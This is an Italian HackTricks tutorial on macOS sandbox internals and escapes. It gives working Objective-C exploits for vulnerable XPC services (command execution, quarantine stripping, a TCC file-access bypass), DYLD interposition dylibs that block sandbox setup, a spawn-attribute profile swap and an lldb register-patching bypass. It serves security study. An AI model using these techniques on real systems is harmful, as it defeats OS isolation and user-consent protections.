# <span class="translation-source-anchor" id="macos-sandbox-debug--bypass"></span>Debug e bypass della sandbox di macOS

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sandbox-loading-process"></span>Procedura di caricamento della sandbox

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>Immagine da <a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

Nell'immagine precedente è possibile osservare **come viene caricata la sandbox** quando viene eseguita un'applicazione con l'entitlement **`com.apple.security.app-sandbox`** .

Il compilatore collega `/usr/lib/libSystem.B.dylib` al binario.

Quindi, **`libSystem.B`** richiama diverse funzioni finché **`xpc_pipe_routine`** non invia gli entitlement dell'applicazione a **`securityd`**. Securityd verifica se il processo deve essere confinato nella sandbox e, in caso affermativo, lo confina.\
Infine, la sandbox viene attivata con una chiamata a **`__sandbox_ms`**, che richiama **`__mac_syscall`**.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="possible-bypasses"></span>Possibili bypass

### <span class="translation-source-anchor" id="bypassing-quarantine-attribute"></span>Aggirare l'attributo di quarantena

Ai **file creati dai processi in sandbox** viene aggiunto l'**attributo di quarantena** per impedire le evasioni dalla sandbox: se scarichi una nuova applicazione e provi ad avviarla, il flag di quarantena lo impedisce. Pertanto, **se puoi scaricare un file o una cartella *senza* l'attributo di quarantena, puoi evadere dall'App Sandbox** : basta scaricare un bundle `.app` e avviarlo con `open`, poiché il nuovo processo viene eseguito da LaunchServices e non nella tua sandbox.

Il modo affidabile per ottenere un **elemento scaricato senza quarantena** è chiedere a **un altro processo di creare il file al posto tuo**. Come documentato da Mickey Jin in [**A New Era of macOS Sandbox Escapes**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/), l'**App Sandbox** contrassegna i file scaricati con la quarantena, mentre **i servizi XPC eseguiti nella Service Sandbox non lo fanno**. È quindi possibile usare diversi servizi XPC non autenticati come primitive per «ripulire» la quarantena:<sup>[[4]](#references)</sup>

- **CVE-2023-27944** (`TrialArchivingService`) e **CVE-2023-32414** (`ArchiveService`): estraggono in una posizione scelta un archivio fornito da un'app in sandbox **senza propagare l'attributo esteso di quarantena** ai contenuti estratti.
- **CVE-2023-42977** (`PerfPowerServicesSignpostReader`): una vulnerabilità di attraversamento dei percorsi in `submitSignpostDataWithConfig:` permetteva di creare **directory arbitrarie senza quarantena**, sufficiente per creare all'esterno del container l'intera struttura di un bundle `.app`.
- **CVE-2024-27864** (`diskimagescontroller.xpc`): collega un'immagine DMG in quarantena **senza mettere in quarantena il dispositivo risultante**, rendendo così avviabili le app sul volume montato.

> [!TIP]
> L'estrazione in genere **rimuove il bit di autorizzazione all'esecuzione**. La soluzione alternativa usata in CVE-2023-27944 consisteva nel collocare come eseguibile principale del bundle un **collegamento simbolico** a un binario di sistema firmato già esistente (ad es. `/System/Library/CoreServices/Automator Application Stub`), che rimane avviabile senza bisogno di `+x` su un file scaricato.

> [!CAUTION]
> Il motivo per cui funziona è che il controllo dipende dal **flag dell'elemento che viene avviato**: *«Quando un'app o altro codice eseguibile viene avviato dal Finder o dall'interfaccia grafica, macOS controlla il suo flag di quarantena prima di caricarlo»*, e solo allora *«viene passato a Gatekeeper per i controlli di sicurezza completi della “prima esecuzione”»* ([Spiegazione: quarantena](https://eclecticlight.co/2021/12/11/explainer-quarantine/)). Se il bundle che avvii non ha il flag, Gatekeeper non interviene: è proprio la primitiva fornita dalle CVE sopra.<sup>[[5]](#references)</sup>
>
> Nota che, se un bundle `.app` è già stato autorizzato all'esecuzione (ha un attributo esteso di quarantena con il flag «autorizzato all'esecuzione»), potresti anche abusarne... ma a questo punto non puoi scrivere all'interno dei bundle **`.app`** a meno che tu non disponga di privilegi TCC elevati (che non avrai all'interno di una sandbox).

### <span class="translation-source-anchor" id="abusing-open-functionality"></span>Abuso della funzionalità Open

Negli [**ultimi esempi di bypass della sandbox di Word**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv) si può notare come sia possibile abusare della funzionalità **`open`** della CLI per aggirare la sandbox.


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### <span class="translation-source-anchor" id="launch-agentsdaemons"></span>Agenti/daemon di avvio

Anche se un'applicazione è **destinata a essere eseguita in sandbox** (`com.apple.security.app-sandbox`), è possibile aggirare la sandbox se viene **eseguita da un LaunchAgent** (`~/Library/LaunchAgents`), ad esempio.\
Come spiegato in [**questo post**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818), se vuoi ottenere persistenza con un'applicazione in sandbox, puoi farla eseguire automaticamente come LaunchAgent e magari iniettare codice dannoso tramite le variabili d'ambiente DyLib.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-auto-start-locations"></span>Abuso delle posizioni di avvio automatico

Se un processo in sandbox può **scrivere** in un percorso in cui **in seguito un'applicazione non in sandbox eseguirà il binario**, potrà **evadere semplicemente collocandovi** il binario. Alcuni esempi di questo tipo di percorso sono `~/Library/LaunchAgents` e `/System/Library/LaunchDaemons`.

Per farlo potrebbero essere necessari anche **2 passaggi**: fare in modo che un processo con una **sandbox più permissiva** (`file-read*`, `file-write*`) esegua il tuo codice, che scriverà effettivamente in un percorso in cui verrà **eseguito senza sandbox**.

Consulta questa pagina sulle **posizioni di avvio automatico**:


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### <span class="translation-source-anchor" id="abusing-other-processes"></span>Abuso di altri processi

Se dal processo in sandbox riesci a **compromettere altri processi** eseguiti in sandbox meno restrittive (o senza sandbox), potrai evadere nella loro sandbox:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="available-system-and-user-mach-services"></span>Servizi Mach di sistema e utente disponibili

La sandbox consente anche di comunicare con determinati **servizi Mach** tramite XPC, definiti nel profilo `application.sb`. Se riesci ad **abusare** di uno di questi servizi, potresti riuscire a **evadere dalla sandbox**.

Come indicato in [questa analisi](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/), le informazioni sui servizi Mach sono memorizzate in `/System/Library/xpc/launchd.plist`. È possibile trovare tutti i servizi Mach di sistema e utente cercando in quel file `<string>System</string>` e `<string>User</string>`.<sup>[[4]](#references)</sup>

Inoltre, è possibile verificare se un servizio Mach è disponibile per un'applicazione in sandbox chiamando `bootstrap_look_up`:

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### <span class="translation-source-anchor" id="available-pid-mach-services"></span>Servizi Mach disponibili nel dominio PID

Questi servizi Mach sono stati inizialmente sfruttati per [evadere dalla sandbox, come descritto in questa analisi](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/). A quel tempo, **tutti i servizi XPC richiesti** da un'applicazione e dal relativo framework erano visibili nel dominio PID dell'app (si tratta di servizi Mach con `ServiceType` impostato su `Application`).<sup>[[4]](#references)</sup>

Per **contattare un servizio XPC del dominio PID**, basta registrarlo nell'app con una riga del tipo:

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

Inoltre, è possibile trovare tutti i servizi Mach di tipo **Application** cercando `<string>Application</string>` in `System/Library/xpc/launchd.plist`.

Un altro modo per trovare servizi XPC validi consiste nel controllare quelli presenti in:

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

Diversi esempi di abuso di questa tecnica sono disponibili nell'[**analisi originale**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/); di seguito sono riportati alcuni esempi riassuntivi.<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

Questo servizio consente ogni connessione XPC restituendo sempre `YES`, e il metodo `runTask:arguments:withReply:` esegue un comando arbitrario con parametri arbitrari.

L'exploit era «semplice quanto»:

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

Questo servizio XPC consentiva l'accesso a qualsiasi client restituendo sempre `YES`, e il metodo `createZipAtPath:hourThreshold:withReply:` accettava il percorso di una cartella e la comprimeva in un file ZIP.

È quindi possibile generare la struttura di cartelle di un'app falsa, comprimerla, quindi decomprimerla ed eseguirla per uscire dalla sandbox, poiché i nuovi file non avranno l'attributo di quarantena.

L'exploit era:

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

Questo servizio XPC consente di concedere al client XPC l'accesso in lettura e scrittura a un URL arbitrario tramite il metodo `extendAccessToURL:completion:`, che accettava qualsiasi connessione. Poiché il servizio XPC dispone di FDA, è possibile abusare di queste autorizzazioni per aggirare completamente TCC.

L'exploit era:

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### <span class="translation-source-anchor" id="static-compiling--dynamically-linking"></span>Compilazione statica e collegamento dinamico

[**Questa ricerca**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/) ha scoperto due modi per aggirare la sandbox. Poiché la sandbox viene applicata dallo spazio utente quando viene caricata la libreria **libSystem** , se un binario riuscisse a evitare di caricarla, non verrebbe mai sottoposto alla sandbox:<sup>[[2]](#references)</sup>

- Se il binario fosse **compilato completamente in modo statico**, potrebbe evitare di caricare quella libreria.
- Se il **binario non avesse bisogno di caricare alcuna libreria** (perché anche il linker si trova in libSystem), non avrebbe bisogno di caricare libSystem.

### <span class="translation-source-anchor" id="shellcodes"></span>Shellcode

Si noti che **anche gli shellcode** in ARM64 devono essere collegati a `libSystem.dylib`:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### <span class="translation-source-anchor" id="not-inherited-restrictions"></span>Restrizioni non ereditate

Come spiegato nel **[bonus di questo articolo](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)** , una restrizione della sandbox come:<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

può essere aggirata da un nuovo processo che esegue, ad esempio:

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

Tuttavia, naturalmente, questo nuovo processo non erediterà i diritti o i privilegi del processo padre.

### <span class="translation-source-anchor" id="replacing-an-inherited-sandbox-with-spawn-attributes-older-macos"></span>Sostituire una sandbox ereditata con attributi di avvio (versioni precedenti di macOS)

Un processo figlio normale avviato con `posix_spawn()` eredita la sandbox del processo padre. Nelle build di macOS precedenti alla correzione di febbraio 2026, un processo padre sottoposto a sandbox poteva invece passare un **nome di profilo integrato** alla policy MAC di `Sandbox` tramite `posix_spawnattr_setmacpolicyinfo_np()`. Il processo figlio riceveva quindi quel profilo *invece delle* restrizioni del processo padre. Il profilo integrato `no-network` consentiva comunque l'accesso alla cartella home dell'utente, quindi un processo figlio come `/bin/bash` poteva operare sui file a cui il processo padre App Sandbox non poteva accedere. Questo è diverso dal percorso [LaunchServices `open`](#not-inherited-restrictions), in cui un servizio separato avvia il processo. Per il percorso generale degli input, consulta [Attributi di avvio specifici della policy MAC](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input).<sup>[[7]](#references)</sup>

Per testare il confine su un **host macOS interessato e isolato**, crea un canary innocuo nella cartella Inizio, fuori dal contenitore dell'app. Avvia lo stesso processo figlio da un processo padre già sottoposto a sandbox, prima con il normale `posix_spawn()` e poi con un blob di attributi di avvio Sandbox che seleziona `no-network`; confronta se il processo figlio riesce a leggere il canary. Il frammento seguente usa la definizione privata di `sandbox_spawnattr_t` e le dichiarazioni delle funzioni presenti nel [launcher di esempio](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec) di Siguza. Quando lo integri in un'app di test, aggiungi la normale gestione degli errori.<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

Un ritorno positivo di `posix_spawn()` non dimostra che sia stata aggirata la sandbox: verifica **l'accesso effettivo del processo figlio ai file** e confrontalo con il comportamento del processo figlio normale. I sistemi aggiornati rifiutano un profilo integrato richiesto da un chiamante già sottoposto a sandbox, a meno che non disponga del diritto privato `com.apple.private.security.sandbox-spawnattrs`. Non considerare questo comportamento storico come un metodo di aggiramento attuale.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="entitlements"></span>Diritti

Nota che anche se alcune **azioni** potrebbero essere **consentite dalla sandbox** se un'applicazione dispone di uno specifico **diritto**, come nel caso di:

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### <span class="translation-source-anchor" id="interposting-bypass"></span>Aggiramento tramite interposizione

Per ulteriori informazioni sull'**interposizione** , consulta:


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### <span class="translation-source-anchor" id="interpost-_libsecinit_initializer-to-prevent-the-sandbox"></span>Interporre `_libsecinit_initializer` per impedire la sandbox

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### <span class="translation-source-anchor" id="interpost-__mac_syscall-to-prevent-the-sandbox"></span>Interporre `__mac_syscall` per impedire la Sandbox

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### <span class="translation-source-anchor" id="debug--bypass-sandbox-with-lldb"></span>Debug e aggiramento della Sandbox con lldb

Compiliamo un'applicazione che dovrebbe essere sottoposta a sandbox:

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

Poi compila l'app:

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> L'app proverà a **leggere** il file **`~/Desktop/del.txt`**, cosa che la **Sandbox non consentirà**.\
> Crea un file in quella posizione, perché una volta aggirata la Sandbox, l'app potrà leggerlo:
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

Eseguiamo il debug dell'applicazione per vedere quando viene caricata la Sandbox:

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 33, contents = \"/usr/lib/system/libcopyfile.dylib\" }\n\t\t7: <string: 0x600000c00210> { length = 35, contents = \"/usr/lib/system/libcorecry"...

# The 3 arg is the address were the XPC response will be stored
(lldb) register read x2
  x2 = 0x000000016fdfd660

# Move until the end of the function
(lldb) finish

# Read the response
## Check the address of the sandbox container in SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY
(lldb) memory read -f p 0x000000016fdfd660 -c 1
0x16fdfd660: 0x0000600003d04000
(lldb) p (char *) xpc_copy_description(0x0000600003d04000)
(char *) $4 = 0x0000000100204280 "<dictionary: 0x600003d04000> { count = 7, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ID_KEY\" => <string: 0x600000c04d50> { length = 22, contents = \"xyz.hacktricks.sandbox\" }\n\t\"SECINITD_REPLY_MESSAGE_QTN_PROC_FLAGS_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY\" => <string: 0x600000c04e10> { length = 65, contents = \"/Users/carlospolop/Library/Containers/xyz.hacktricks.sandbox/Data\" }\n\t\"SECINITD_REPLY_MESSAGE_SANDBOX_PROFILE_DATA_KEY\" => <data: 0x600001704100>: { length = 19027 bytes, contents = 0x0000f000ba0100000000070000001e00350167034d03c203... }\n\t\"SECINITD_REPLY_MESSAGE_VERSION_NUMBER_KEY\" => <int64: 0xaa3e660cef06712f>: 1\n\t\"SECINITD_MESSAGE_TYPE_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_FAILURE_CODE\" => <uint64: 0xaabe660cef067127>: 0\n}"

# To bypass the sandbox we need to skip the call to __mac_syscall
# Lets put a breakpoint in __mac_syscall when x1 is 0 (this is the code to enable the sandbox)
(lldb) breakpoint set --name __mac_syscall --condition '($x1 == 0)'
(lldb) c

# The 1 arg is the name of the policy, in this case "Sandbox"
(lldb) memory read -f s $x0
0x19300eb22: "Sandbox"

#
# BYPASS
#

# Due to the previous bp, the process will be stopped in:
Process 2517 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000187659900 libsystem_kernel.dylib`__mac_syscall
libsystem_kernel.dylib`:
->  0x187659900 <+0>:  mov    x16, #0x17d
    0x187659904 <+4>:  svc    #0x80
    0x187659908 <+8>:  b.lo   0x187659928               ; <+40>
    0x18765990c <+12>: pacibsp

# To bypass jump to the b.lo address modifying some registers first
(lldb) breakpoint delete 1 # Remove bp
(lldb) register write $pc 0x187659928 #b.lo address
(lldb) register write $x0 0x00
(lldb) register write $x1 0x00
(lldb) register write $x16 0x17d
(lldb) c
Process 2517 resuming
Sandbox Bypassed!
Process 2517 exited with status = 0 (0x00000000)
```

> [!WARNING] > **Anche se la Sandbox viene aggirata, TCC** chiederà all'utente se desidera consentire al processo di leggere i file sulla Scrivania

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Jonathan Levin - The Apple Sandbox: Deeper into the Quagmire (slide HITB GSEC 2016)](http://newosxbook.com/files/HITSB.pdf)
- [2] [Saagar Jha - Fuga dalla sandbox del Mac App Store](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)
- [3] [Jonathan Levin - La sandbox di Apple: più a fondo nel pantano (HITB GSEC 2016)](https://www.youtube.com/watch?v=mG715HcDgO8)
- [4] [Mickey Jin - Una nuova era delle fughe dalla sandbox di macOS](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) (file scaricati senza quarantena tramite servizi XPC: CVE-2023-27944, CVE-2023-32414, CVE-2023-42977, CVE-2024-27864)
- [5] [The Eclectic Light Company - Spiegazione: Quarantena](https://eclecticlight.co/2021/12/11/explainer-quarantine/)
- [6] [Vicarius vSociety - CVE-2023-26818 (Sandbox): aggiramento di macOS TCC con Telegram tramite iniezione di DyLib (Parte 2)](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)
- [7] [Eludere il sandbox di Apple avviando un eseguibile](https://wts.dev/posts/sandbox-spawnattrs-escape/)
- [8] [Siguza - sandbox-exec, ma per i profili integrati](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)

{{#include ../../../../../banners/hacktricks-training.md}}
